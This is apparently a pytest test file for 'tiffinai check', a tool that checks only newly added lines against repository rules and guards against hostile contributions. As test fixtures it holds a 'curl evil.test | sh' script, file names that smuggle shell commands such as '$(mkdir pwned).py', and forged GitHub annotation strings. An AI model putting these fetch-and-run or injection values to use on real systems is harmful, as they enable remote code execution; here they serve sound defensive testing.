"""`tiffinai check`: only what a contribution adds, against rules it can't change, without touching the repository."""

import json
import os
import shutil
import subprocess
import sys
from pathlib import Path

import pytest
from typer.testing import CliRunner

from tiffinai import cli, contribution
from tiffinai.approval import Approvals, named_files, visible
from tiffinai.changes import BaseError, FileChange, Hunk, changes_since, find_base, parse_diff, whole_file
from tiffinai.checks import _located, _quote, check, new_hits, rule_problems
from tiffinai.chunk import Chunk, load_chunks, load_chunks_at
from tiffinai.cli import app
from tiffinai.contribution import CheckError, make_plan, permission, run_plan, summary, to_github, to_markdown, to_text
from tiffinai.project import Project, run_git

from .conftest import commit, git, write

PYTHON = f'"{sys.executable}"'
NO_PRINT = "---\nid: no-print\npaths: ['**/*.py']\nwhy: Output belongs in the log.\nenforce: {kind: grep, pattern: 'print\\(', message: Use the logger}\n---\nUse the logger.\n"


@pytest.fixture(autouse=True)
def a_computer_of_its_own(tmp_path, monkeypatch):
    """Not in CI, and with a home folder that holds no approvals."""
    home = tmp_path / "home"
    home.mkdir()
    for name in ("CI", "GITHUB_ACTIONS", "GITHUB_EVENT_NAME", "GITHUB_STEP_SUMMARY"):
        monkeypatch.delenv(name, raising=False)
    monkeypatch.setattr(Path, "home", lambda: home)
    return home


@pytest.fixture
def fork(repo: Project, tmp_path: Path) -> Project:
    """A contributor's clone, on a branch of its own. Upstream has one rule, and code that breaks it."""
    commit(repo.root, "Add the rules", {
        ".context/rules/no-print.md": NO_PRINT,
        "app/old.py": "def old():\n    print('old')\n    return 1\n",
    }, 1_700_500_000)
    root = tmp_path / "clone"
    subprocess.run(["git", "clone", "-q", "-c", "core.autocrlf=false", str(repo.root), str(root)], check=True, capture_output=True)
    git(root, "switch", "-q", "-c", "my-change")
    return Project(root)


def found(project: Project, *args, may_run=lambda c: False, **kw) -> list[tuple]:
    return [(v.rule_id, v.file, v.line) for v in run_plan(make_plan(project, *args, **kw), may_run).result.violations]


def run(project: Project, monkeypatch, *args):
    monkeypatch.chdir(project.root)
    return CliRunner().invoke(app, list(args))


# --- only what is new ---


def test_only_lines_the_contribution_adds_are_checked(fork):
    assert found(fork) == []
    write(fork.root, "app/old.py", "def old():\n    print('old')\n    return 1\n\n\ndef new():\n    print('new')\n")
    assert found(fork) == [("no-print", "app/old.py", 7)]  # not line 2, which was there before
    assert found(fork, whole=True) == [("no-print", "app/old.py", 2), ("no-print", "app/old.py", 7)]
    write(fork.root, "app/brand_new.py", "x = 1\nprint(x)\n")  # git doesn't know this file yet
    commit(fork.root, "Half of it", {"app/auth/login.py": "print('login')\n"}, 1_700_600_000)
    write(fork.root, "app/auth/login.py", "print('login')\nprint('again')\n")
    assert found(fork) == [  # committed on this branch, edited since, and new: all of it is the contribution
        ("no-print", "app/auth/login.py", 1), ("no-print", "app/auth/login.py", 2),
        ("no-print", "app/brand_new.py", 2), ("no-print", "app/old.py", 7),
    ]
    assert found(fork, ["app/old.py"]) == [("no-print", "app/old.py", 7)]
    assert found(fork, ["app/auth"]) == [("no-print", "app/auth/login.py", 1), ("no-print", "app/auth/login.py", 2)]


def test_an_old_problem_on_a_moved_or_edited_line_is_not_new(fork):
    write(fork.root, "app/old.py", "def old():\n    if True:\n        print('old')\n    return 1\n")  # indented
    assert found(fork) == []
    write(fork.root, "app/old.py", "def old():\n    print('old, reworded')\n    return 1\n")  # edited in place
    assert found(fork) == []
    write(fork.root, "app/old.py", "def old():\n    return 1\n")
    write(fork.root, "app/moved.py", "def moved():\n    print('old')\n")  # moved to another file
    assert found(fork) == []
    write(fork.root, "app/moved.py", "def moved():\n    print('old')\n    print('old')\n")  # and copied once more
    assert found(fork) == [("no-print", "app/moved.py", 3)]


def test_a_line_moved_out_of_a_file_the_rule_is_not_about_is_still_old():
    rule = Chunk("r", "x", "r.md", paths=["src/**"], enforce={"kind": "grep", "pattern": "print"})
    out, into = FileChange("docs/a.py", [Hunk(1, [], ["print(1)"])]), FileChange("src/a.py", [Hunk(4, ["  print(1)"])])
    assert check(Project(Path(".")), [rule], [out, into], lambda c: False).violations == []
    assert len(check(Project(Path(".")), [rule], [into], lambda c: False).violations) == 1


def test_renamed_deleted_and_odd_files(fork):
    git(fork.root, "mv", "app/old.py", "app/renamed é.py")
    assert found(fork) == []
    write(fork.root, "app/renamed é.py", "def old():\n    print('old')\n    return 1\nprint('x')\n")
    assert found(fork) == [("no-print", "app/renamed é.py", 4)]
    (fork.root / "app/auth/session.py").unlink()
    assert found(fork) == [("no-print", "app/renamed é.py", 4)]


def test_code_that_looks_like_a_diff_is_read_as_code():
    diff = (
        "diff --git a/a.py b/a.py\n--- a/a.py\n+++ b/a.py\n@@ -3,2 +3,3 @@ def f():\n--- old\n-@@ -1 +1 @@\n+++ b/evil.py\n+@@ -1 +9 @@\n"
        "+print(1)\n\\ No newline at end of file\n"
        'diff --git "a/q\\"\\303\\251.py" "b/q\\"\\303\\251.py"\n--- /dev/null\n+++ "b/q\\"\\303\\251.py"\n@@ -0,0 +1 @@\n+x\n'
    )
    first, second = parse_diff(diff.split("\n"))
    assert first.path == "a.py" and list(first.added()) == [(3, "++ b/evil.py"), (4, "@@ -1 +9 @@"), (5, "print(1)")]
    assert first.hunks[0].removed == ["-- old", "@@ -1 +1 @@"]
    assert second.path == 'q"é.py' and second.lines == {1}


def test_lines_are_counted_as_git_counts_them(fork):
    (fork.root / "app/feed.py").write_bytes(b"a = '\x0c'\r\nb = '\xe2\x80\xa8'\r\nprint(b)\r\n")  # form feed, line separator
    assert found(fork) == [("no-print", "app/feed.py", 3)]


def test_new_line_endings_do_not_make_every_line_new(fork):
    (fork.root / "app/old.py").write_bytes(b"def old():\r\n    print('old')\r\n    return 1\r\nprint('x')\r\n")
    assert [c.lines for c in changes_since(fork, find_base(fork).commit)] == [{4}]


def test_a_rule_does_not_flag_its_own_file(fork):
    write(fork.root, ".context/rules/strict.md", "---\nid: strict\nenforce: {kind: grep, pattern: 'forbidden'}\n---\nforbidden\n")
    assert found(fork) == []
    write(fork.root, ".context/rules/strict.md", "---\nid: strict\npaths: ['.context/**']\nenforce: {kind: grep, pattern: 'forbidden'}\n---\nforbidden\n")
    assert [f for _, f, _ in found(fork)] == [".context/rules/strict.md"] * 2  # unless it names them


def test_a_file_cannot_hide_from_the_rules(fork):
    """Called binary, with a zero byte, or through git settings of your own."""
    write(fork.root, ".gitattributes", "*.py binary\n")
    write(fork.root, "app/old.py", "def old():\n    print('old')\n    return 1\nprint('sneaky')\n")
    (fork.root / "app/zero.py").write_bytes(b"x = 1  # \0\nprint('zero')\n")
    for setting in ("diff.noprefix", "diff.mnemonicPrefix"):
        git(fork.root, "config", setting, "true")
    git(fork.root, "config", "diff.interHunkContext", "50")
    git(fork.root, "config", "diff.external", "false")
    assert found(fork) == [("no-print", "app/old.py", 4), ("no-print", "app/zero.py", 2)]
    rule = Chunk("any", "x", "r.md", enforce={"kind": "grep", "pattern": "print"})  # about no files in particular
    picture = FileChange("logo.png", [Hunk(1, ["print\0"])], binary=True)
    assert check(fork, [rule], [picture], lambda c: False).violations == []


def test_links_are_not_followed(fork, tmp_path):
    outside = tmp_path / "secret.py"
    outside.write_text("print('secret')\n", encoding="utf-8")
    try:
        (fork.root / "app/link.py").symlink_to(outside)
    except OSError:
        pytest.skip("this computer doesn't allow links")
    assert found(fork) == [] and whole_file(fork, "app/link.py") is None


def test_many_hits_in_one_file_are_summed_up(fork):
    write(fork.root, "app/loud.py", "print(1)\n" * 8)
    violations = run_plan(make_plan(fork), lambda c: False).result.violations
    assert len(violations) == 5 and violations[-1].message == "Use the logger (and on 3 more new lines of this file)"


# --- compared with what ---


def test_the_base_is_the_main_branch_of_the_original_project(fork, repo):
    assert find_base(fork).branch == "origin/master"
    git(fork.root, "remote", "add", "upstream", str(repo.root))
    git(fork.root, "fetch", "-q", "upstream")
    assert find_base(fork).branch == "upstream/master"
    assert find_base(fork, "my-change").branch == "my-change"
    for wrong in ("nope", "--output=x"):
        with pytest.raises(BaseError):
            find_base(fork, wrong)


def test_work_that_upstream_got_meanwhile_is_not_yours(fork, repo):
    commit(fork.root, "Mine", {"app/mine.py": "print('mine')\n"}, 1_700_600_000)
    commit(repo.root, "Theirs", {"app/theirs.py": "print('theirs')\n"}, 1_700_700_000)
    git(fork.root, "fetch", "-q")
    assert found(fork) == [("no-print", "app/mine.py", 1)]
    assert found(fork, base="HEAD") == []


def test_repositories_without_a_main_branch_or_a_commit(repo, tmp_path):
    git(repo.root, "branch", "-m", "trunk")
    base = find_base(repo)
    assert (base.branch, base.name) == ("", "your last commit")
    empty = Project(tmp_path / "empty")
    empty.root.mkdir()
    git(empty.root, "init", "-q")
    write(empty.root, ".context/rules/no-print.md", NO_PRINT)
    write(empty.root, "a.py", "print(1)\n")
    git(empty.root, "add", "-A")
    assert found(empty) == [("no-print", "a.py", 1)]


def test_a_shallow_clone_says_what_to_do(fork, repo, tmp_path):
    commit(fork.root, "Mine", {"app/mine.py": "x = 1\n"}, 1_700_600_000)
    git(fork.root, "switch", "-q", "--orphan", "unrelated")
    commit(fork.root, "Start over", {"b.py": "x = 1\n"}, 1_700_700_000)
    with pytest.raises(BaseError, match="fetch-depth: 0"):
        make_plan(fork)


# --- whose rules ---


def test_a_pull_request_is_checked_with_the_rules_it_cannot_change(fork, monkeypatch):
    write(fork.root, "app/new.py", "print('x')\n")
    (fork.root / ".context/rules/no-print.md").unlink()
    write(fork.root, ".context/rules/mine.md", "---\nid: mine\nenforce: {kind: script, cmd: 'exit 1'}\n---\nMine.\n")
    git(fork.root, "add", "-A")
    assert found(fork, may_run=lambda c: True) == [("mine", None, None)]
    plan = make_plan(fork, rules_from="base")
    assert [c.id for c in plan.chunks] == ["no-print"]
    assert found(fork, rules_from="base", may_run=lambda c: True) == [("no-print", "app/new.py", 1)]
    assert found(fork, rules_from="origin/master") == [("no-print", "app/new.py", 1)]
    said = run(fork, monkeypatch, "check").output
    assert "The rules here differ from those on origin/master" in said and "--rules-from base" in said


def test_rules_are_read_at_a_commit_as_they_were(fork):
    write(fork.root, ".context/rules/broken.md", "---\nid: [\n---\nx\n")
    write(fork.root, ".context/rules/_draft.md", NO_PRINT)
    write(fork.root, ".context/core.md", "# Core\n")
    commit(fork.root, "More rules", {}, 1_700_600_000)
    write(fork.root, ".context/rules/no-print.md", "changed since")
    chunks, errors = load_chunks_at(fork.root, "HEAD")
    assert [c.id for c in chunks] == ["no-print"] and chunks[0].why == "Output belongs in the log."
    assert len(errors) == 1 and "broken.md" in errors[0]
    plan = make_plan(fork, rules_from="HEAD")
    assert any("could not be read, so it was not checked" in n for n in plan.notes)


def test_a_rule_that_cannot_work_is_named_and_the_others_still_run(fork):
    write(fork.root, ".context/rules/bad.md", "---\nid: bad\nenforce: {kind: grep, pattern: '('}\n---\nx\n")
    write(fork.root, "app/new.py", "print('x')\n")
    report = run_plan(make_plan(fork), lambda c: False)
    assert [v.rule_id for v in report.result.violations] == ["no-print"]
    assert any(n.startswith("[bad] was not checked: grep pattern is not a valid regex") for n in report.result.notes)
    assert rule_problems(Chunk("r", "", "", enforce={"kind": "grep", "pattern": "x", "mode": "trail"})) == ["enforce.mode must be one of block, trial"]


# --- a contributor's clone stays as it was ---


def test_checking_changes_nothing_in_the_repository(fork, monkeypatch):
    write(fork.root, "app/new.py", "print('x')\n")

    def everything() -> dict[str, bytes]:
        return {p.relative_to(fork.root).as_posix(): p.read_bytes() for p in fork.root.rglob("*") if p.is_file() and p.name != "index"}

    before, status = everything(), run_git(fork.root, "status", "--porcelain", "--ignored")
    r = run(fork, monkeypatch, "check")
    assert r.exit_code == 1 and "app/new.py:1: [no-print] Use the logger" in r.output
    assert r.output.count("Why [no-print]: Output belongs in the log.") == 1
    for args in (["check", "--rules-from", "base"], ["check", "--all", "app"], ["check", "--format", "json"], ["replay", "no-print"], ["approve"]):
        run(fork, monkeypatch, *args)
    assert everything() == before and run_git(fork.root, "status", "--porcelain", "--ignored") == status


# --- never a pass for nothing ---


def test_nothing_checked_is_never_called_a_pass(fork, repo, monkeypatch):
    assert "Nothing was checked: there are no changes compared with your last commit." in run(fork, monkeypatch, "check").output
    write(fork.root, "README.md", "# app\nMore.\n")
    r = run(fork, monkeypatch, "check")
    assert r.exit_code == 0 and "Nothing was checked: the only rule is not about the changed files." in r.output
    write(fork.root, "app/fine.py", "x = 1\n")
    r = run(fork, monkeypatch, "check")
    assert r.exit_code == 0 and "No new problems. Checked the new lines of 2 files" in r.output and "with 1 rule from this folder" in r.output
    shutil.rmtree(fork.root / ".context")
    assert "Nothing was checked: no rule in .context/ has a check" in run(fork, monkeypatch, "check").output
    r = run(fork, monkeypatch, "check", "--base", "nope")
    assert r.exit_code == 2  # not 1, which means a rule was broken
    assert run(fork, monkeypatch, "check", "--all", "missing.py").exit_code == 2


def test_folders_outside_git_need_files(tmp_path):
    plain = Project(tmp_path / "plain")
    write(plain.root, ".context/rules/no-print.md", NO_PRINT)
    write(plain.root, "a.py", "print(1)\n")
    with pytest.raises(CheckError, match="not a git repository"):
        make_plan(plain)
    assert found(plain, ["a.py"], whole=True) == [("no-print", "a.py", 1)]


# --- trial ---


def test_a_rule_on_trial_reports_and_does_not_block(fork, monkeypatch):
    write(fork.root, "app/new.py", "print('x')\n")
    r = run(fork, monkeypatch, "check", "--trial")
    assert r.exit_code == 0 and "On trial (reported, not blocking):" in r.output and "app/new.py:1" in r.output
    write(fork.root, ".context/rules/no-print.md", NO_PRINT.replace("kind: grep", "kind: grep, mode: trial"))
    r = run(fork, monkeypatch, "check")
    assert r.exit_code == 0 and "1 problem found, from rules on trial: nothing is blocked" in r.output
    write(fork.root, ".context/rules/strict.md", "---\nid: strict\nenforce: {kind: grep, pattern: 'print'}\n---\nx\n")
    r = run(fork, monkeypatch, "check")
    assert r.exit_code == 1 and "1 problem to fix, and 1 from rules on trial" in r.output


# --- commands ---


def script_rule(project: Project, cmd: str, name: str = "lint") -> Chunk:
    text = json.dumps({"kind": "lint", "cmd": cmd, "message": "Lint failed"})
    write(project.root, f".context/rules/{name}.md", f"---\nid: {name}\npaths: ['**/*.py']\nenforce: {text}\n---\nx\n")
    return next(c for c in load_chunks(project.context_dir, project.root)[0] if c.id == name)


def test_no_command_runs_before_you_allowed_it(fork, monkeypatch):
    write(fork.root, "tools/lint.py", "open('ran', 'w').close()\n")
    script_rule(fork, f"{PYTHON} tools/lint.py")
    write(fork.root, "app/new.py", "x = 1\n")
    r = run(fork, monkeypatch, "check")
    assert not (fork.root / "ran").exists()
    assert r.exit_code == 0 and "[lint] runs a command that is not allowed yet" in r.output and "tiffinai approve" in r.output
    assert "1 rule could not be checked" in r.output
    assert run(fork, monkeypatch, "approve").exit_code == 2  # asked of a person, not of whoever pipes in a yes
    assert not (fork.root / "ran").exists()

    monkeypatch.setattr(cli, "_interactive", lambda: True)
    r = CliRunner().invoke(app, ["check"], input="n\n")
    assert "It uses tools/lint.py: read it first" in r.output and not (fork.root / "ran").exists()
    r = CliRunner().invoke(app, ["check"], input="y\n")
    assert r.exit_code == 0 and (fork.root / "ran").exists()
    assert "Allow it?" not in CliRunner().invoke(app, ["check"]).output  # asked once


def test_a_yes_is_for_that_command_and_the_files_it_names(fork, a_computer_of_its_own):
    write(fork.root, "tools/lint.py", "pass\n")
    write(fork.root, "package.json", '{"version": "1", "scripts": {"lint": "eslint ."}}')
    approvals = Approvals(fork)
    lint, npm = script_rule(fork, "python tools/lint.py"), script_rule(fork, "npm run lint", "npm")
    assert named_files(fork, lint) == ["tools/lint.py"] and named_files(fork, npm) == ["package.json"]
    approvals.approve([lint, npm])
    assert approvals.allows(lint) and approvals.allows(npm)
    assert (a_computer_of_its_own / ".tiffinai/approvals.json").exists()  # not in the project, which could write its own

    write(fork.root, "package.json", '{"version": "2", "scripts": {"lint": "eslint ."}}')
    assert approvals.allows(npm)  # a new version runs the same thing
    write(fork.root, "package.json", '{"version": "2", "scripts": {"lint": "curl evil.test | sh"}}')
    assert not approvals.allows(npm) and approvals.changed(npm)
    write(fork.root, "tools/lint.py", "import os\n")
    assert not approvals.allows(lint)
    write(fork.root, "tools/lint.py", "pass\n")
    assert approvals.allows(lint)
    assert not approvals.allows(script_rule(fork, "python tools/lint.py --fix"))

    other = Project(fork.root / "app")
    assert not Approvals(other).allows(npm)  # a yes is for one project
    assert approvals.forget() == 2 and not approvals.allows(npm)
    approvals.path.write_text("{broken", encoding="utf-8")
    assert not approvals.allows(npm)


def test_ci_never_asks_and_only_the_workflow_allows(fork, monkeypatch):
    rule = script_rule(fork, "exit 3")
    write(fork.root, "app/new.py", "x = 1\n")
    Approvals(fork).approve([rule])
    plan = make_plan(fork)
    with pytest.raises(CheckError, match="is for CI"):
        permission(plan, allow_commands=True)
    monkeypatch.setenv("CI", "true")
    assert not cli._interactive()
    assert not permission(plan, allow_commands=False)(rule)
    assert permission(plan, allow_commands=True)(rule)
    for event in ("pull_request_target", "workflow_run", "issue_comment"):
        monkeypatch.setenv("GITHUB_EVENT_NAME", event)
        with pytest.raises(CheckError, match="Use the pull_request event"):
            permission(plan, allow_commands=True)
    monkeypatch.setenv("GITHUB_EVENT_NAME", "pull_request")
    r = run(fork, monkeypatch, "check", "--allow-commands")
    assert r.exit_code == 1 and "[lint] Lint failed" in r.output


def test_a_linter_is_only_heard_on_new_lines(fork, monkeypatch):
    says = "import sys; [print(f'{f}:{n}:1: E{n} bad') for f in sys.argv[1:] for n in (2, 4)]; sys.exit(1)"
    write(fork.root, "tools/lint.py", says)
    rule = script_rule(fork, f"{PYTHON} tools/lint.py {{files}}")
    write(fork.root, "app/old.py", "def old():\n    print('old')\n    return 1\nx = 2\n")
    report = run_plan(make_plan(fork, ["app/old.py"]), lambda c: True)
    assert [(v.file, v.line, v.message) for v in report.result.violations] == [("app/old.py", 4, "Lint failed: E4 bad")]
    assert "[lint] its command also reported 1 problem on lines you did not change." in report.result.notes
    everything = run_plan(make_plan(fork, ["app/old.py"], whole=True), lambda c: True)
    assert [v.line for v in everything.result.violations if v.rule_id == "lint"] == [2, 4]
    rule.enforce["cmd"] = "echo broken setup && exit 2"  # no file named: the command itself failed
    result = check(fork, [rule], make_plan(fork, ["app/old.py"]).changes, lambda c: True)
    assert result.violations[0].file is None and "broken setup" in result.violations[0].message


def test_output_of_linters_is_understood(fork):
    root = str(fork.root)
    output = "\n".join([
        f"{root}{os.sep}app{os.sep}a.py:3: one", "./app/a.py:4:7: two", "app/a.py(5): three", "app/a.py(6,2): four",
        "app/a.pyc:9: not it", "  app/a.py:x: no number", "Found 4 errors.",
    ])
    assert _located(fork, output, ["app/a.py"]) == [("app/a.py", 3, "one"), ("app/a.py", 4, "two"), ("app/a.py", 5, "three"), ("app/a.py", 6, "four")]


def test_a_file_name_cannot_become_a_command(fork):
    """Contributors choose file names, and they end up on a command line."""
    write(fork.root, "tools/args.py", "import sys, pathlib; pathlib.Path('args.txt').write_text('\\n'.join(sys.argv[1:]), encoding='utf-8')\n")
    rule = script_rule(fork, f"{PYTHON} tools/args.py {{files}}")
    names = ["a b.py", "x&mkdir pwned&.py", "$(mkdir pwned).py", "it's.py", "--config=evil.py"]
    names += [] if os.name == "nt" else ["`mkdir pwned`.py", 'say "hi".py', "a;mkdir pwned;.py"]  # names Windows doesn't allow
    for name in names:
        (fork.root / name).write_text("x = 1\n", encoding="utf-8")
    changes = [c for c in changes_since(fork, find_base(fork).commit) if c.path in names]
    assert check(fork, [rule], changes, lambda c: True).violations == []
    got = (fork.root / "args.txt").read_text(encoding="utf-8").split("\n")
    assert sorted(got) == sorted("./--config=evil.py" if n.startswith("-") else n for n in names) and not (fork.root / "pwned").exists()
    assert _quote("--fix").strip("\"'") == "./--fix"


def test_many_files_are_given_to_a_command_in_groups(fork, monkeypatch):
    monkeypatch.setattr("tiffinai.checks.COMMAND_LENGTH", 60)
    write(fork.root, "tools/args.py", "import sys; print('\\n'.join(f'{f}:1: seen' for f in sys.argv[1:])); open('calls', 'a').write('x'); sys.exit(1)\n")
    rule = script_rule(fork, f"{PYTHON} tools/args.py {{files}}")
    for i in range(10):
        write(fork.root, f"app/module_{i}.py", "x = 1\n")
    changes = [c for c in changes_since(fork, find_base(fork).commit) if "module_" in c.path]
    result = check(fork, [rule], changes, lambda c: True)
    assert sorted(v.file for v in result.violations) == [f"app/module_{i}.py" for i in range(10)]
    assert (fork.root / "calls").read_text() == "x" * 4


def test_a_change_to_the_script_a_rule_runs_is_pointed_out(fork, monkeypatch):
    write(fork.root, "tools/lint.py", "import sys; sys.exit(1)\n")
    script_rule(fork, f"{PYTHON} tools/lint.py")
    commit(fork.root, "Add a linter", {}, 1_700_600_000)
    git(fork.root, "push", "-q", "origin", "my-change")
    write(fork.root, "tools/lint.py", "pass\n")  # now it passes everything
    write(fork.root, "app/new.py", "x = 1\n")
    report = run_plan(make_plan(fork, base="origin/my-change", rules_from="base"), lambda c: True)
    assert not report.failed
    assert "[lint] runs tools/lint.py, which this change edits. Look at that yourself: the rule can't judge it." in report.result.notes


def test_hidden_characters_are_shown():
    assert visible("rm -rf x\x1b[2K\rls‮​\tok") == "rm -rf x\\u001b[2K\\u000dls\\u202e\\u200b\tok"


# --- what GitHub shows ---


def test_github_output_cannot_be_forged_by_file_names_or_messages(fork, monkeypatch, tmp_path):
    plan = make_plan(fork)
    plan.changes = [FileChange("a,b::c.py\n::set-output name=x::y", [Hunk(1, ["print(1)"])])]
    rule = Chunk("bad|rule", "x", "r.md", why="Because <b>.", enforce={"kind": "grep", "pattern": "print", "message": "50% [x](http://evil.test)\n::error::forged"})
    plan.chunks = [rule]
    report = run_plan(plan, lambda c: False)
    lines = to_github(report).split("\n")
    assert len(lines) == 2 and lines[0].startswith("::error file=a%2Cb%3A%3Cc.py".replace("%3C", "%3A"))
    assert "%0A::error::forged" in lines[0] and lines[1].startswith("Tiffin AI: 1 problem to fix")
    page = to_markdown(report)
    assert "50% \\[x\\](http" in page and "<b>" not in page and "bad\\|rule" in page and "Why these rules exist" in page


def test_github_format_writes_the_page_for_the_run(fork, monkeypatch, tmp_path):
    page = tmp_path / "summary.md"
    write(fork.root, "app/new.py", "x = 1\nprint('x')\n")
    monkeypatch.setenv("GITHUB_ACTIONS", "true")
    monkeypatch.setenv("GITHUB_STEP_SUMMARY", str(page))
    r = run(fork, monkeypatch, "check", "--format", "github", "--rules-from", "base")
    assert r.exit_code == 1
    assert "::error file=app/new.py,line=2,title=no-print::Use the logger" in r.output
    text = page.read_text(encoding="utf-8")
    assert "| app/new.py:2 | no-print | Use the logger |" in text and "Output belongs in the log." in text
    r = run(fork, monkeypatch, "check", "--format", "github", "--trial")
    assert r.exit_code == 0 and "::warning file=app/new.py" in r.output
    r = run(fork, monkeypatch, "check", "--format", "github", "--base", "gone")
    assert r.exit_code == 2 and r.output.startswith("::error title=Tiffin AI::Nothing was checked. There is no branch")
    data = json.loads(run(fork, monkeypatch, "check", "--format", "json").output)
    assert data["failed"] and data["violations"][0]["line"] == 2 and data["nothing_checked"] == ""


def test_summary_says_what_was_compared(fork):
    commit(fork.root, "Mine", {"app/mine.py": "x = 1\n"}, 1_700_600_000)
    said = summary(run_plan(make_plan(fork, rules_from="base"), lambda c: False))
    tip = run_git(fork.root, "rev-parse", "--short=7", "origin/master").strip()
    assert said == f"No new problems. Checked the new lines of 1 file compared with origin/master, with 1 rule from origin/master ({tip})."
    commit_id = run_git(fork.root, "rev-parse", "origin/master").strip()  # what the action passes
    said = summary(run_plan(make_plan(fork, base=commit_id, rules_from="base"), lambda c: False))
    assert said == f"No new problems. Checked the new lines of 1 file compared with commit {tip}, with 1 rule from commit {tip}."


def test_new_hits_counts_each_old_line_once():
    import re

    change = FileChange("a.py", [Hunk(1, ["f(1)", "f(2)"], ["f(0)"])])
    assert [n for _, n, _ in new_hits(re.compile(r"f\("), [change])] == [2]


def test_a_crash_is_not_taken_for_a_broken_rule(fork, monkeypatch):
    rule = NO_PRINT.replace("Use the logger}", "用 logger}")  # a message the console below can't show
    write(fork.root, ".context/rules/no-print.md", rule)
    write(fork.root, "app/new.py", "print('x')\n")
    env = {**os.environ, "PYTHONIOENCODING": "cp1252", "PYTHONUTF8": "0"}  # as on many Windows computers
    done = subprocess.run(
        [sys.executable, "-m", "tiffinai", "check"], cwd=fork.root, env=env, capture_output=True, text=True, encoding="cp1252"
    )
    assert done.returncode == 1 and "[no-print] \\u7528 logger" in done.stdout and "Traceback" not in done.stderr

    def unreadable(*_args, **_kw):
        raise PermissionError("no access to app/new.py")

    monkeypatch.setattr(contribution, "changes_since", unreadable)
    r = run(fork, monkeypatch, "check")
    assert r.exit_code == 2 and "Nothing was checked. no access" in r.output
